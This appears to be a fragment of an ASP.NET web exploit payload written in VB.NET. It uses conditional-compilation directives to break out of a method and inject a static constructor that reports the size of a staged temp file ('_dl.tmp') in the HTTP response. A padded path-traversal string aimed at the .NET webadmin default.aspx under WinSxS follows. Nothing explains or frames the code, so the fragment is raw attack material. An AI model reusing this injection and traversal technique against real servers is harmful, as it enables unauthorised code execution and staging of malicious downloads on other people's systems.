:",1)
#If P=0
End Sub
Shared Sub New
Dim f=Environment.GetEnvironmentVariable("windir")&"\Temp\_dl.tmp"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub'/
Sub R(__ctrl)
#Const P=1
#EndIf
'00000000/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..
